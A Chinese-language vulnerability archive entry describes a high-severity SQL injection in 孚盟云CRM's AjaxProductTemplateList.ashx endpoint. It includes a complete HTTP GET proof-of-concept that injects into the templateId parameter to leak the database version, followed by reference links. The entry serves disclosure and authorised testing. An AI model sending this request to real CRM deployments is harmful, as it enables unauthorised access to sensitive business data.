---
title: 孚盟云CRM AjaxProductTemplateList.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2025-09-24'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10232.html
biupoc_url: https://poc.biu.life/ti/RHtt-7O70xqQIA0PmSOTTBcSJVtv4r93qzv1ij82_RCtzdS4k0kH0cIB8e0nF5QK6czuhHn14STZT8tzpY7CiUR2UEzOhwJCPR_Sd7Z7obuws2Qx
references:
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxProductTemplateList-sqli.html
- https://www.wlaqsys.com/archives/12062
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
- https://www.ddpoc.com/DVB-2022-3831.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 孚盟云CRM AjaxProductTemplateList.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RHtt-7O70xqQIA0PmSOTTBcSJVtv4r93qzv1ij82_RCtzdS4k0kH0cIB8e0nF5QK6czuhHn14STZT8tzpY7CiUR2UEzOhwJCPR_Sd7Z7obuws2Qx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2025-09-24
- **PoC 状态**：Public

## 描述

孚盟云CRM AjaxProductTemplateList.ashx SQL注入漏洞,攻击者通过该漏洞可以获取数据库敏感信息。

## PoC

```http
GET /m/Dingding/Ajax/AjaxProductTemplateList.ashx?method=SendMail&templateId=-1'and+1=@@VERSION-- HTTP/1.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Priority: u=0, i
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
```

独立文件：[`pocs/2025/2025_孚盟云crm-ajaxproducttemplatelist-ashx-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云crm-ajaxproducttemplatelist-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10232.html
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxProductTemplateList-sqli.html
- https://www.wlaqsys.com/archives/12062
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
- https://www.ddpoc.com/DVB-2022-3831.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
